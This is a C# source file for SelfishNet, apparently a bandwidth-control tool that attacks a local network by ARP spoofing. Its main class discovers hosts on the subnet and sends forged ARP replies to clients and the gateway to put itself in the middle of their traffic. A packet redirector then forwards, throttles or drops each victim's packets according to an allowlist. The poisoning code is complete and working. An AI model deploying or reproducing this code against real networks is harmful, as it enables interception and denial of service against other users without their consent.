using PcapNet;
using System;
using System.Collections.Generic;
using System.Net;
using System.Net.NetworkInformation;
using System.Runtime.InteropServices;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace SelfishNet
{
    public class CArp : IDisposable
    {
        private bool isListeningArp;

        private bool isRedirecting;

        private bool isDiscovering;

        private PcList pcList;

        private NetworkInterface networkInterface;

        private CPcapNet pcaparp;

        private CPcapNet pcapredirect;

        // Keep ARP capture and ARP injection on separate Npcap handles. The capture
        // loop owns pcaparp; all ARP sends are serialized through pcapsend.
        private CPcapNet pcapsend;
        private readonly object arpSendSync = new object();
        private readonly object spoofDiagnosticSync = new object();
        private readonly Dictionary<string, DateTime> lastSpoofDiagnosticUtc =
            new Dictionary<string, DateTime>(StringComparer.OrdinalIgnoreCase);

        private Task arpListenerTask;
        private Task discoveryTask;
        private Task redirectorTask;
        private readonly Action<string> errorReporter;

        private readonly object accessPolicySync = new object();

        private HashSet<string> allowedIpv4 = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

        private bool blockAllExceptAllowed;

        //private Thread arpListenerThread;

        //private Thread redirectorThread;

        //private Thread discoveringThread;

        //private EventWaitHandle arpListenerThreadTerminated;

        //private EventWaitHandle redirectorThreadTerminated;

        //private EventWaitHandle discovererThreadTerminated;

        public byte[] localIP;

        public byte[] localMAC;

        public byte[] netmask;

        public byte[] routerIP;

        public byte[] routerMAC;

        public byte[] broadcastMac;

        public CArp(NetworkInterface networkInterface, PcList pclist, Action<string> errorHandler = null)
        {
            errorReporter = errorHandler;
            pcList = pclist;
            this.networkInterface = networkInterface;
            IPInterfaceProperties ipProperties = networkInterface.GetIPProperties();

            foreach (UnicastIPAddressInformation address in ipProperties.UnicastAddresses)
            {
                if (address.Address == null ||
                    address.Address.AddressFamily != System.Net.Sockets.AddressFamily.InterNetwork ||
                    address.IPv4Mask == null)
                    continue;
                localIP = address.Address.GetAddressBytes();
                netmask = address.IPv4Mask.GetAddressBytes();
                break;
            }

            localMAC = networkInterface.GetPhysicalAddress().GetAddressBytes();

            foreach (GatewayIPAddressInformation gateway in ipProperties.GatewayAddresses)
            {
                if (gateway.Address == null ||
                    gateway.Address.AddressFamily != System.Net.Sockets.AddressFamily.InterNetwork ||
                    IPAddress.Any.Equals(gateway.Address) ||
                    IPAddress.None.Equals(gateway.Address))
                    continue;
                routerIP = gateway.Address.GetAddressBytes();
                break;
            }

            byte[] numArray = new byte[6];
            broadcastMac = numArray;
            int num1 = 0;
            do
            {
                numArray[num1] = 255;
                num1++;
            }
            while (num1 < 6);
            pcaparp = new CPcapNet();
            pcapredirect = new CPcapNet();
            pcapsend = new CPcapNet();
            //arpListenerThreadTerminated = new EventWaitHandle(false, EventResetMode.AutoReset);
            //redirectorThreadTerminated = new EventWaitHandle(false, EventResetMode.AutoReset);
            //discovererThreadTerminated = new EventWaitHandle(false, EventResetMode.AutoReset);
            isListeningArp = false;
            isDiscovering = false;
            isRedirecting = false;
        }

        private void ReportError(string message)
        {
            if (errorReporter != null)
            {
                errorReporter(message);
                return;
            }

            MessageBox.Show(message, "SelfishNet", MessageBoxButtons.OK, MessageBoxIcon.Error);
        }

        private bool EnsureArpSendHandle()
        {
            lock (arpSendSync)
            {
                if (pcapsend == null)
                    pcapsend = new CPcapNet();
                if (pcapsend.nicHandle != IntPtr.Zero)
                    return true;

                string error = null;
                if (!pcapsend.pcapnet_openLive(networkInterface.Id, 65535, 0, 1, error))
                {
                    ReportError("Could not open the dedicated ARP send handle on the selected adapter.");
                    return false;
                }
                return true;
            }
        }

        private int SendArpPacket(byte[] packet)
        {
            lock (arpSendSync)
            {
                if (!EnsureArpSendHandle())
                    return -1;
                return pcapsend.pcapnet_sendpacket(packet);
            }
        }

        private void ReportSpoofDiagnostic(string address, string details, bool failed)
        {
            if (errorReporter == null || string.IsNullOrWhiteSpace(address))
                return;

            DateTime now = DateTime.UtcNow;
            lock (spoofDiagnosticSync)
            {
                DateTime last;
                if (lastSpoofDiagnosticUtc.TryGetValue(address, out last) &&
                    now - last < (failed ? TimeSpan.FromSeconds(10) : TimeSpan.FromSeconds(30)))
                    return;
                lastSpoofDiagnosticUtc[address] = now;
            }

            errorReporter("ARP spoof " + (failed ? "send failure" : "send result") +
                " for " + address + ": " + details);
        }

        /// <summary>
        /// Configures the optional IPv4 allowlist. When enabled, the packet
        /// forwarder passes only listed client addresses. The local PC and
        /// detected gateway are never blocked by this policy.
        /// </summary>
        public void SetAccessPolicy(bool enabled, IEnumerable<IPAddress> allowedAddresses)
        {
            HashSet<string> nextAllowed = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            if (allowedAddresses != null)
            {
                foreach (IPAddress address in allowedAddresses)
                {
                    if (address != null && address.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                    {
                        nextAllowed.Add(address.ToString());
                    }
                }
            }

            lock (accessPolicySync)
            {
                allowedIpv4 = nextAllowed;
                blockAllExceptAllowed = enabled;
            }
        }

        private bool ShouldForward(PC device)
        {
            if (device == null || device.isGateway || device.isLocalPc)
            {
                return true;
            }

            lock (accessPolicySync)
            {
                if (blockAllExceptAllowed)
                {
                    return allowedIpv4.Contains(device.ip.ToString());
                }
            }

            lock (device)
            {
                return device.redirect;
            }
        }
        private async Task arpListener()
        {
            byte[] numArray = null;
            packet_headers packetHeader = null;
            isListeningArp = true;
            do
            {
                if (pcaparp.pcapnet_next_ex(out packetHeader, out numArray) == 0 ||
                    numArray == null || numArray.Length < 42)
                {
                    continue;
                }

                if (numArray[12] != 8 || numArray[13] != 6 || numArray[20] != 0 ||
                    (numArray[21] != 1 && numArray[21] != 2))
                {
                    continue;
                }

                byte[] numArray1 = new byte[6];
                byte[] numArray2 = new byte[4];
                byte[] numArray3 = new byte[6];
                Array.Copy(numArray, 6, numArray1, 0, 6);
                Array.Copy(numArray, 22, numArray3, 0, 6);
                Array.Copy(numArray, 28, numArray2, 0, 4);

                // Learn hosts from ARP requests as well as replies.
                if (tools.areValuesEqual(numArray1, localMAC) ||
                    tools.areValuesEqual(numArray3, localMAC) ||
                    numArray2[0] == 0 || numArray2[0] >= 224 ||
                    tools.areValuesEqual(numArray2, localIP))
                {
                    continue;
                }
                PC pC = new PC()
                {
                    ip = new IPAddress(numArray2),
                    mac = new PhysicalAddress(numArray3),
                    CapDown = 0,
                    CapUp = 0,
                    isLocalPc = false,
                    name = "",
                    nbPacketReceivedSinceLastReset = 0,
                    nbPacketSentSinceLastReset = 0,
                    redirect = true,
                    timeSinceLastRarp = DateTime.Now,
                    totalPacketReceived = 0,
                    totalPacketSent = 0
                };
                if (!tools.areValuesEqual(numArray2, routerIP))
                {
                    pC.isGateway = false;
                }
                else
                {
                    routerMAC = numArray3;
                    pC.isGateway = true;
                }
                pcList.addPcToList(pC);
                await Task.Delay(20);
            }
            while (isListeningArp);
            //arpListenerThreadTerminated.Set();
        }

        public byte[] buildArpPacket(byte[] destMac, byte[] srcMac, short arpType, byte[] arpSrcMac, byte[] arpSrcIp, byte[] arpDestMac, byte[] arpDestIP)
        {
            byte[] numArray = new byte[42];
            Array.Copy(destMac, 0, numArray, 0, 6);
            Array.Copy(srcMac, 0, numArray, 6, 6);
            numArray[12] = 8;
            numArray[13] = 6;
            numArray[14] = 0;
            numArray[15] = 1;
            numArray[16] = 8;
            numArray[17] = 0;
            numArray[18] = 6;
            numArray[19] = 4;
            numArray[20] = 0;
            numArray[21] = (byte)arpType;
            Array.Copy(arpSrcMac, 0, numArray, 22, 6);
            Array.Copy(arpSrcIp, 0, numArray, 28, 4);
            Array.Copy(arpDestMac, 0, numArray, 32, 6);
            Array.Copy(arpDestIP, 0, numArray, 38, 4);
            return numArray;
        }

        public void completeUnspoof()
        {
            PC router = pcList.getRouter();
            if (router != null)
            {
                int num = 0;
                if (0 < pcList.pclist.Count)
                {
                    do
                    {
                        CArp cArp = this;
                        cArp.UnSpoof(((PC)cArp.pcList.pclist[num]).ip, router.ip);
                        num++;
                    }
                    while (num < pcList.pclist.Count);
                }
            }
        }

        private async Task Discoverer()
        {
            int num;
            int num1;
            int num2;
            isDiscovering = true;
            IPAddress pAddress = new IPAddress(netmask);
            char[] chrArray = new char[] { '.', '\u0003' };
            string[] strArrays = pAddress.ToString().Split(chrArray);
            int[] numArray = new int[4];
            int num3 = 0;
            do
            {
                numArray[num3] = Convert.ToInt32(strArrays[num3]);
                num3++;
            }
            while (num3 < 4);
            IPAddress pAddress1 = new IPAddress(localIP);
            char[] chrArray1 = new char[] { '.', '\u0003' };
            string[] strArrays1 = pAddress1.ToString().Split(chrArray1);
            int[] numArray1 = new int[4];
            int num4 = 0;
            do
            {
                numArray1[num4] = Convert.ToInt32(strArrays1[num4]);
                num4++;
            }
            while (num4 < 4);
            int num5 = numArray[0];
            int num6 = 256 - num5;
            int num7 = numArray1[0] / num6 * num6;
            int num8 = (255 - num5) / num6 + num7;
            if (num8 < num7 - num5 + 256)
            {
                do
                {
                    int num9 = numArray[1];
                    int num10 = -num9;
                    int num11 = numArray1[1] / (num10 + 256) * (num10 + 256);
                    int num12 = (num10 + 255) / (num10 + 256) + num11;
                    if (num12 < num11 - num9 + 256)
                    {
                        do
                        {
                            int num13 = numArray[2];
                            int num14 = -num13;
                            int num15 = numArray1[2] / (num14 + 256) * (num14 + 256);
                            int num16 = (num14 + 255) / (num14 + 256) + num15;
                            if (num16 < num15 - num13 + 256)
                            {
                                int num17 = numArray1[3];
                                int num18 = numArray[3];
                                do
                                {
                                    int num19 = -num18;
                                    int num20 = num17 / (num19 + 256) * (num19 + 256);
                                    int num21 = (num19 + 255) / (num19 + 256) + num20;
                                    if (num21 < num20 - num18 + 256)
                                    {
                                        while (isDiscovering)
                                        {
                                            string[] str = new string[] { num8.ToString(), ".", num12.ToString(), ".", num16.ToString(), ".", num21.ToString() };
                                            FindMac(string.Concat(str));
                                            //Thread.Sleep(5);
                                            await Task.Delay(5);
                                            num21++;
                                            num18 = numArray[3];
                                            int num22 = 256 - num18;
                                            num17 = numArray1[3];
                                            if (num21 >= num17 / num22 * num22 - num18 + 256)
                                            {
                                                goto Label1;
                                            }
                                        }
                                        //discovererThreadTerminated.Set();
                                        return;
                                    }
                                Label1:
                                    num16++;
                                    num13 = numArray[2];
                                    num2 = 256 - num13;
                                }
                                while (num16 < numArray1[2] / num2 * num2 - num13 + 256);
                            }
                            num12++;
                            num9 = numArray[1];
                            num1 = 256 - num9;
                        }
                        while (num12 < numArray1[1] / num1 * num1 - num9 + 256);
                    }
                    num8++;
                    num5 = numArray[0];
                    num = 256 - num5;
                }
                while (num8 < numArray1[0] / num * num - num5 + 256);
            }
            isDiscovering = false;
            //discovererThreadTerminated.Set();
        }

        //protected virtual void Dispose(bool flag)
        //{
        //	if (!flag)
        //	{
        //		Finalize();
        //	}
        //	else
        //	{
        //		~CArp();
        //	}
        //}

        //public sealed override void Dispose()
        //{
        //	//Dispose(true);
        //	GC.SuppressFinalize(this);
        //}

        public void FindMac(string ip)
        {
            string str = null;
            if (!EnsureArpSendHandle())
                return;

            byte[] addressBytes = tools.getIpAddress(ip).GetAddressBytes();
            byte[] numArray = broadcastMac;
            byte[] numArray1 = localMAC;
            int result = SendArpPacket(buildArpPacket(
                numArray, numArray1, 1, numArray1, localIP, numArray, addressBytes));
            if (result != 0)
                ReportError("ARP discovery request send failed for " + ip + " (Npcap result " + result + ").");
        }

        public void findMacRouter()
        {
            CArp cArp = this;
            cArp.FindMac((new IPAddress(cArp.routerIP)).ToString());
        }

        private void redirector()
        {
            byte[] packet = null;
            packet_headers packetHeader = null;
            isRedirecting = true;
            byte[] sourceMac = new byte[6];
            byte[] sourceIp = new byte[4];
            byte[] destinationIp = new byte[4];
            PC router = pcList.getRouter();
            if (router != null && router.mac != null &&
                !router.mac.Equals(PhysicalAddress.None))
            {
                routerMAC = router.mac.GetAddressBytes();
            }

            if (routerMAC == null || routerMAC.Length != 6)
            {
                ReportError("No gateway MAC was found on the selected network adapter.");
                isRedirecting = false;
                return;
            }

            // These counters are local to the single redirector loop. They observe
            // each decision without changing the packet forwarding policy.
            DateTime nextTrafficDiagnosticUtc = DateTime.UtcNow.AddSeconds(15);
            long capturedPackets = 0;
            long capturedBytes = 0;
            long captureReadErrors = 0;
            long malformedPackets = 0;
            long localPackets = 0;
            long sourceMatches = 0;
            long sourceNoMap = 0;
            long sourcePolicyDrops = 0;
            long sourceRateDrops = 0;
            long sourceSendFailures = 0;
            long sourceForwardedPackets = 0;
            long sourceForwardedBytes = 0;
            long destinationMatches = 0;
            long destinationNoMap = 0;
            long destinationPolicyDrops = 0;
            long destinationRateDrops = 0;
            long destinationMissingMac = 0;
            long destinationSendFailures = 0;
            long destinationForwardedPackets = 0;
            long destinationForwardedBytes = 0;

            while (isRedirecting)
            {
                DateTime now = DateTime.UtcNow;
                if (now >= nextTrafficDiagnosticUtc)
                {
                    if (errorReporter != null)
                    {
                        string summary =
                            "Traffic redirector 15s: captured=" + capturedPackets +
                            " packets/" + capturedBytes + " bytes; readErrors=" + captureReadErrors +
                            "; malformed=" + malformedPackets +
                            "; local=" + localPackets +
                            "; srcMatch=" + sourceMatches +
                            "; srcNoMap=" + sourceNoMap +
                            "; srcPolicyDrop=" + sourcePolicyDrops +
                            "; srcRateDrop=" + sourceRateDrops +
                            "; srcSendFail=" + sourceSendFailures +
                            "; srcSent=" + sourceForwardedPackets + "/" + sourceForwardedBytes + " bytes" +
                            "; dstMatch=" + destinationMatches +
                            "; dstNoMap=" + destinationNoMap +
                            "; dstPolicyDrop=" + destinationPolicyDrops +
                            "; dstRateDrop=" + destinationRateDrops +
                            "; dstNoMac=" + destinationMissingMac +
                            "; dstSendFail=" + destinationSendFailures +
                            "; dstSent=" + destinationForwardedPackets + "/" + destinationForwardedBytes + " bytes.";
                        try
                        {
                            errorReporter(summary);
                        }
                        catch
                        {
                            // A diagnostic sink must never stop packet forwarding.
                        }
                    }

                    capturedPackets = 0;
                    capturedBytes = 0;
                    captureReadErrors = 0;
                    malformedPackets = 0;
                    localPackets = 0;
                    sourceMatches = 0;
                    sourceNoMap = 0;
                    sourcePolicyDrops = 0;
                    sourceRateDrops = 0;
                    sourceSendFailures = 0;
                    sourceForwardedPackets = 0;
                    sourceForwardedBytes = 0;
                    destinationMatches = 0;
                    destinationNoMap = 0;
                    destinationPolicyDrops = 0;
                    destinationRateDrops = 0;
                    destinationMissingMac = 0;
                    destinationSendFailures = 0;
                    destinationForwardedPackets = 0;
                    destinationForwardedBytes = 0;
                    nextTrafficDiagnosticUtc = now.AddSeconds(15);
                }

                int result = pcapredirect.pcapnet_next_ex(out packetHeader, out packet);
                if (result == 0)
                    continue;
                if (result < 0)
                {
                    captureReadErrors++;
                    continue;
                }
                if (packetHeader == null || packet == null ||
                    packetHeader.caplen < 34 || packet.Length < 34)
                {
                    malformedPackets++;
                    continue;
                }

                capturedPackets++;
                capturedBytes += packetHeader.caplen;

                // Classify traffic by the IPv4 endpoint belonging to a client.
                // Do not rely on the Ethernet source being exactly routerMAC:
                // some routers/APs use a proxy or bridged MAC for downstream
                // frames, which previously made every download packet look
                // like an unknown upload-side frame and dropped its counter.
                Array.Copy(packet, 6, sourceMac, 0, 6);
                Array.Copy(packet, 26, sourceIp, 0, 4);
                Array.Copy(packet, 30, destinationIp, 0, 4);

                if (tools.areValuesEqual(sourceMac, localMAC) ||
                    tools.areValuesEqual(sourceIp, localIP))
                {
                    localPackets++;
                    if (tools.areValuesEqual(sourceIp, localIP))
                        pcList.getLocalPC().nbPacketSentSinceLastReset += (int)packetHeader.caplen;
                    continue;
                }

                PC uploadClient = pcList.getPCFromIP(sourceIp);
                if (uploadClient != null && !uploadClient.isGateway && !uploadClient.isLocalPc)
                {
                    sourceMatches++;
                    if (!ShouldForward(uploadClient))
                    {
                        sourcePolicyDrops++;
                        continue;
                    }
                    if (!uploadClient.TryConsumePacket(false, (int)packetHeader.caplen))
                    {
                        sourceRateDrops++;
                        continue;
                    }

                    Array.Copy(routerMAC, 0, packet, 0, 6);
                    Array.Copy(localMAC, 0, packet, 6, 6);
                    int sendResult = pcapredirect.pcapnet_sendpacket(packet);
                    if (sendResult == 0)
                    {
                        Interlocked.Add(ref uploadClient.totalPacketSentBytes, (long)packetHeader.caplen);
                        uploadClient.nbPacketSentSinceLastReset += (int)packetHeader.caplen;
                        sourceForwardedPackets++;
                        sourceForwardedBytes += packetHeader.caplen;
                    }
                    else
                    {
                        sourceSendFailures++;
                    }
                    continue;
                }
                sourceNoMap++;

                // Destination-IP matches are the download direction.
                PC downloadClient = pcList.getPCFromIP(destinationIp);
                if (downloadClient != null && !downloadClient.isGateway && !downloadClient.isLocalPc)
                {
                    destinationMatches++;
                    if (!ShouldForward(downloadClient))
                    {
                        destinationPolicyDrops++;
                        continue;
                    }
                    if (!downloadClient.TryConsumePacket(true, (int)packetHeader.caplen))
                    {
                        destinationRateDrops++;
                        continue;
                    }

                    if (downloadClient.mac == null ||
                        downloadClient.mac.Equals(PhysicalAddress.None))
                    {
                        destinationMissingMac++;
                        continue;
                    }

                    Array.Copy(downloadClient.mac.GetAddressBytes(), 0, packet, 0, 6);
                    Array.Copy(localMAC, 0, packet, 6, 6);
                    int sendResult = pcapredirect.pcapnet_sendpacket(packet);
                    if (sendResult == 0)
                    {
                        Interlocked.Add(ref downloadClient.totalPacketReceivedBytes, (long)packetHeader.caplen);
                        downloadClient.nbPacketReceivedSinceLastReset += (int)packetHeader.caplen;
                        destinationForwardedPackets++;
                        destinationForwardedBytes += packetHeader.caplen;
                    }
                    else
                    {
                        destinationSendFailures++;
                    }
                    continue;
                }
                destinationNoMap++;

                if (tools.areValuesEqual(destinationIp, localIP))
                {
                    localPackets++;
                    pcList.getLocalPC().nbPacketReceivedSinceLastReset += (int)packetHeader.caplen;
                }
            }
        }

        private static void WaitForLoop(Task task)
        {
            if (task == null)
            {
                return;
            }

            try
            {
                task.Wait(TimeSpan.FromSeconds(3));
            }
            catch (AggregateException)
            {
                // A stopped capture loop may complete with a native-driver error.
            }
        }

        private void _007ECArp()
        {
            isDiscovering = false;
            isListeningArp = false;
            isRedirecting = false;

            WaitForLoop(discoveryTask);
            WaitForLoop(arpListenerTask);
            WaitForLoop(redirectorTask);

            if (pcaparp != null && pcaparp.nicHandle != IntPtr.Zero)
            {
                try { completeUnspoof(); }
                catch (Exception ex) { ReportError("Could not restore ARP entries during shutdown: " + ex.Message); }
            }

            if (pcaparp != null && pcaparp.nicHandle != IntPtr.Zero)
            {
                pcaparp.pcapnet_close();
            }
            if (pcapredirect != null && pcapredirect.nicHandle != IntPtr.Zero)
            {
                pcapredirect.pcapnet_close();
            }
            if (pcapsend != null && pcapsend.nicHandle != IntPtr.Zero)
            {
                pcapsend.pcapnet_close();
            }
        }

        public void Spoof(IPAddress ip1, IPAddress ip2)
        {
            TrySpoof(ip1, ip2);
        }

        // Return whether every poison frame was accepted by WinPcap. The background
        // service uses this result to request a fresh ARP mapping instead of marking
        // an IP as enforced when its cached MAC is missing or stale.
        public bool TrySpoof(IPAddress ip1, IPAddress ip2)
        {
            string address = ip1 == null ? "<null>" : ip1.ToString();
            if (ip1 == null || ip2 == null || localMAC == null ||
                localMAC.Length != 6 || localIP == null || localIP.Length != 4)
            {
                ReportSpoofDiagnostic(address, "invalid input or local adapter identity", true);
                return false;
            }
            if (!EnsureArpSendHandle())
            {
                ReportSpoofDiagnostic(address, "dedicated ARP send handle could not be opened", true);
                return false;
            }

            PC client = pcList.getPCFromIP(ip1.GetAddressBytes());
            PC gateway = pcList.getPCFromIP(ip2.GetAddressBytes());
            if (client == null || gateway == null ||
                client.ip == null || gateway.ip == null ||
                client.mac == null || gateway.mac == null ||
                client.mac.Equals(PhysicalAddress.None) ||
                gateway.mac.Equals(PhysicalAddress.None))
            {
                ReportSpoofDiagnostic(address,
                    "missing client/gateway record or MAC (client=" + (client == null ? "missing" :
                    client.mac == null ? "MAC missing" : client.mac.ToString()) +
                    ", gateway=" + (gateway == null ? "missing" :
                    gateway.mac == null ? "MAC missing" : gateway.mac.ToString()) + ")", true);
                return false;
            }

            byte[] clientMac = client.mac.GetAddressBytes();
            byte[] gatewayMac = gateway.mac.GetAddressBytes();
            if (clientMac.Length != 6 || gatewayMac.Length != 6)
                return false;

            try
            {
                // Poison the client's gateway entry: advertise the gateway IP to the client IP.
                int clientGateway = SendArpPacket(buildArpPacket(
                    clientMac, localMAC, 2, localMAC, gateway.ip.GetAddressBytes(),
                    clientMac, client.ip.GetAddressBytes()));
                // Poison the gateway's client entry: advertise the client IP to the gateway IP.
                int gatewayClient = SendArpPacket(buildArpPacket(
                    gatewayMac, localMAC, 2, localMAC, client.ip.GetAddressBytes(),
                    gatewayMac, gateway.ip.GetAddressBytes()));
                int clientLocal = SendArpPacket(buildArpPacket(
                    localMAC, gatewayMac, 2, gatewayMac, gateway.ip.GetAddressBytes(),
                    localMAC, localIP));
                int gatewayLocal = SendArpPacket(buildArpPacket(
                    localMAC, localMAC, 2, clientMac, client.ip.GetAddressBytes(),
                    localMAC, localIP));

                bool success = clientGateway == 0 && gatewayClient == 0 &&
                    clientLocal == 0 && gatewayLocal == 0;
                ReportSpoofDiagnostic(address,
                    "clientGateway=" + clientGateway +
                    ", gatewayClient=" + gatewayClient +
                    ", clientLocal=" + clientLocal +
                    ", gatewayLocal=" + gatewayLocal +
                    ", clientMAC=" + client.mac +
                    ", gatewayMAC=" + gateway.mac,
                    !success);
                return success;
            }
            catch (Exception ex)
            {
                ReportSpoofDiagnostic(address, "exception=" + ex.GetType().Name + ": " + ex.Message, true);
                return false;
            }
        }

        public int startArpDiscovery()
        {
            string str = null;
            if (pcaparp.nicHandle == IntPtr.Zero && !pcaparp.pcapnet_openLive(networkInterface.Id, 65535, 0, 1, str))
            {
                ReportError(string.IsNullOrWhiteSpace(str) ? "Could not open the selected network adapter for ARP listening." : str);
                return -1;
            }
            if (!isDiscovering)
            {
                /* modopt(System.Runtime.CompilerServices.IsConst) */
                //Thread thread = new Thread(new ThreadStart(discoverer));
                //discoveringThread = thread;
                //thread.Start();
                discoveryTask = Task.Factory.StartNew(
                    () => Discoverer(),
                    CancellationToken.None,
                    TaskCreationOptions.LongRunning,
                    TaskScheduler.Default).Unwrap();
            }
            return 0;
        }

        public int startArpListener()
        {
            string str = null;
            if (pcaparp.nicHandle == IntPtr.Zero && !pcaparp.pcapnet_openLive(networkInterface.Id, 65535, 0, 1, str))
            {
                ReportError(string.IsNullOrWhiteSpace(str) ? "Could not open the selected network adapter for packet forwarding." : str);
                return -1;
            }
            if (pcaparp.pcapnet_setFilter("arp", uint.MaxValue) != 0)
            {
                return -2;
            }
            if (!isListeningArp)
            {
                /* modopt(System.Runtime.CompilerServices.IsConst) */
                //Thread thread = new Thread(new ThreadStart(arpListener));
                //arpListenerThread = thread;
                //thread.Start();

                arpListenerTask = Task.Factory.StartNew(
                    () => arpListener(),
                    CancellationToken.None,
                    TaskCreationOptions.LongRunning,
                    TaskScheduler.Default).Unwrap();
            }
            return 0;
        }

        public int startRedirector()
        {
            string str = null;
            if (pcapredirect.nicHandle == IntPtr.Zero && !pcapredirect.pcapnet_openLive(networkInterface.Id, 65535, 0, 1, str))
            {
                ReportError(string.IsNullOrWhiteSpace(str) ? "Could not open the selected network adapter for packet capture." : str);
                return -1;
            }
            if (pcapredirect.pcapnet_setFilter("ip", uint.MaxValue) != 0) // review
            {
                return -2;
            }
            if (!isRedirecting)
            {
                /* modopt(System.Runtime.CompilerServices.IsConst) */
                //Thread thread = new Thread(new ThreadStart(redirector));
                //redirectorThread = thread;
                //thread.Start();

                redirectorTask = Task.Factory.StartNew(
                    redirector,
                    CancellationToken.None,
                    TaskCreationOptions.LongRunning,
                    TaskScheduler.Default);
            }
            return 0;
        }

        public void stopArpDiscovery()
        {
            if (isDiscovering)
            {
                isDiscovering = false;
                //discovererThreadTerminated.WaitOne();
            }
        }

        public void stopArpListener()
        {
            if (isListeningArp)
            {
                isListeningArp = false;
                //arpListenerThreadTerminated.WaitOne();
            }
        }

        public void stopRedirector()
        {
            if (isRedirecting)
            {
                isRedirecting = false;
                //redirectorThreadTerminated.WaitOne();
            }
        }

        public void UnSpoof(IPAddress ip1, IPAddress ip2)
        {
            PC pCFromIP = pcList.getPCFromIP(ip1.GetAddressBytes());
            PC pC = pcList.getPCFromIP(ip2.GetAddressBytes());
            if (pCFromIP != null && pC != null)
            {
                SendArpPacket(buildArpPacket(pCFromIP.mac.GetAddressBytes(), pC.mac.GetAddressBytes(), 1, pC.mac.GetAddressBytes(), pC.ip.GetAddressBytes(), broadcastMac, pCFromIP.ip.GetAddressBytes()));
                SendArpPacket(buildArpPacket(pC.mac.GetAddressBytes(), pCFromIP.mac.GetAddressBytes(), 1, pCFromIP.mac.GetAddressBytes(), pCFromIP.ip.GetAddressBytes(), broadcastMac, pC.ip.GetAddressBytes()));
            }
        }

        protected virtual void Dispose([MarshalAs(UnmanagedType.U1)] bool P_0)
        {
            if (P_0)
            {
                _007ECArp();
            }
            else
            {
                //Finalize();
            }
        }

        // // TODO: override finalizer only if 'Dispose(bool disposing)' has code to free unmanaged resources
        // ~CArp()
        // {
        //     // Do not change this code. Put cleanup code in 'Dispose(bool disposing)' method
        //     Dispose(disposing: false);
        // }

        public void Dispose()
        {
            // Do not change this code. Put cleanup code in 'Dispose(bool disposing)' method
            Dispose(true);
            GC.SuppressFinalize(this);
        }
    }
}
